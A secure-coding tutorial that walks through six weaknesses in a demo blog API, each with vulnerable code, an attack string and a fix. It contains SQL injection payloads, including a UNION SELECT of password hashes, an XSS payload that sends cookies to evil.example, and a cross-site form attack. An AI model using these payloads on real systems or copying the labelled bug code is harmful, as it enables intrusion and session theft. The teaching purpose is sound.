# Worked example: attacking and fixing a small blog API

A blog API, different from the task API, with the same four holes as the lesson. For each one: the
bug, the attack, the fix, and why the fix works. Only try attacks against code you run yourself.

## 1. SQL injection in search

```js
// Bug
router.add('GET', '/posts', ({ res, url }) => {
  const q = url.searchParams.get('q') ?? '';
  const rows = db.prepare(`SELECT id, title FROM posts WHERE published = 1 AND title LIKE '%${q}%'`).all();
  sendJson(res, 200, rows);
});
```

Attack: `GET /posts?q=' OR published = 0 OR title = '` builds

```sql
SELECT id, title FROM posts WHERE published = 1 AND title LIKE '%' OR published = 0 OR title = '%'
```

and returns unpublished drafts. With `UNION SELECT email, password_hash FROM users` it returns another
table entirely. In some databases a `;` adds a second statement, like `DROP TABLE`.

```js
// Fix: the text is a parameter, so it can only ever be a value.
const pattern = `%${q.replace(/[\\%_]/g, c => `\\${c}`)}%`;   // % and _ match literally
db.prepare("SELECT id, title FROM posts WHERE published = 1 AND title LIKE ? ESCAPE '\\'").all(pattern);
```

The database parses the SQL first and receives the value separately, so nothing in the value can
change the query. Escaping quotes by hand, or blocking words like `OR`, is not a fix: there is always
another encoding or keyword. The same rule applies to shell commands: use `execFile('convert', [file])`,
never `exec(\`convert ${file}\`)`.

## 2. Cross-site scripting in a rendered page

```js
// Bug
const page = post => `<article><h1>${post.title}</h1><p>${post.body}</p></article>`;
```

Attack: a post titled `<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">`. Every
reader's browser runs the handler. With an HttpOnly cookie the session cannot be read, but the script
can still click buttons, post as the reader, or show a fake login form.

```js
// Fix 1: escape on output, for the context the value goes into.
const escapeHtml = s => String(s)
  .replaceAll('&', '&amp;').replaceAll('<', '&lt;').replaceAll('>', '&gt;')
  .replaceAll('"', '&quot;').replaceAll("'", '&#39;');
const page = post => `<article><h1>${escapeHtml(post.title)}</h1><p>${escapeHtml(post.body)}</p></article>`;

// Fix 2: a Content-Security-Policy, so injected script would not run even if escaping were missed.
res.setHeader('Content-Security-Policy', "default-src 'self'; script-src 'self'; object-src 'none'");
```

Escape when you output, not when you store: the same title is also used in JSON, emails and CSV, which
each need different escaping. Frameworks do this for you: JSX `{post.title}` and Stencil's
`<h1>{title}</h1>` set text, not HTML. The danger is the escape hatches: `innerHTML`,
`dangerouslySetInnerHTML`, `v-html`. If you must render user HTML (a rich text editor), run it through
a sanitizer like DOMPurify.

## 3. A secret in the code

```js
// Bug
const STRIPE_KEY = 'sk_live_51H...';
const SESSION_SECRET = 'blog-secret';
```

Anyone with the repository (every contributor, every fork, every CI log, and everyone if it is ever
public) can use the key or sign session tokens for any user. Deleting it in a later commit does not
help: it is still in the history.

```js
// Fix: read from the environment, and fail loudly where it matters.
const SESSION_SECRET = process.env.SESSION_SECRET;
if (!SESSION_SECRET && process.env.NODE_ENV === 'production') {
  throw new Error('SESSION_SECRET must be set');
}
```

```
# .env (never committed)          # .env.example (committed, no real values)
SESSION_SECRET=Yf3k...             SESSION_SECRET=
STRIPE_KEY=sk_live_...             STRIPE_KEY=
```

`node --env-file=.env server.js` loads it locally; in production the platform injects the variables
(or a secrets manager does). If a secret leaks: rotate it first (make a new one, revoke the old),
then clean up. Tools like gitleaks and GitHub secret scanning catch them before or after a push.

## 4. Unlimited login attempts

Without a limit, a script tries a list of common passwords against every account. At 50 requests a
second, that is 180,000 guesses an hour.

```js
const limiter = createRateLimiter({ limit: 5, windowMs: 15 * 60 * 1000 });

router.add('POST', '/login', async ({ req, res }) => {
  const { email, password } = validate(credentials, await readJson(req), ['email', 'password']);
  const key = `${req.socket.remoteAddress}|${email.toLowerCase()}`;
  const wait = limiter.retryAfter(key);
  if (wait > 0) {
    res.setHeader('Retry-After', String(wait));
    throw new HttpError(429, 'Too many failed logins. Try again later.');
  }
  const user = findUser(email);
  if (!user || !(await verifyPassword(password, user.passwordHash))) {
    limiter.fail(key);
    throw new HttpError(401, 'Wrong email or password');
  }
  limiter.reset(key);
  // ...issue the session
});
```

Choosing the key is a trade-off. By IP and email (as here): one attacker cannot hammer one account,
and a victim is not locked out by someone else's guesses from another address. By email alone, an
attacker can lock anyone out on purpose. By IP alone, one attacker can try one password against
every account ("password spraying"). Real systems combine limits, add CAPTCHAs or delays, and use
shared storage (Redis) when there are several servers. Behind a proxy, the client's address comes from
`X-Forwarded-For`, which you may only trust if your own proxy sets it.

## 5. CSRF

A page on `evil.example` contains `<form action="https://blog.example/posts/7/delete" method="POST">`
and submits it with script. The browser sends the user's blog cookie along, and the post is deleted.

- `SameSite=Lax` cookies are not sent on cross-site POSTs, which stops this case.
- Never change data on GET: Lax still sends cookies on top-level GET navigations.
- For older browsers or `SameSite=None` cookies, add a CSRF token: a random value in the page that
  the server checks on every change.
- JSON APIs that require `Content-Type: application/json` get some protection from CORS preflights,
  but do not rely on that alone.

## 6. Headers and dependencies

```js
res.setHeader('X-Content-Type-Options', 'nosniff');     // do not guess a different content type
res.setHeader('X-Frame-Options', 'DENY');               // cannot be put in a frame (clickjacking)
res.setHeader('Strict-Transport-Security', 'max-age=31536000; includeSubDomains');  // https only
```

```
npm audit            # known vulnerabilities in your dependency tree
npm audit fix        # upgrade within allowed ranges
npm outdated         # what is behind
```

Every package you install, and every package it installs, runs with your app's permissions. Prefer
few, well-maintained dependencies, commit the lockfile, and update regularly rather than in a panic.
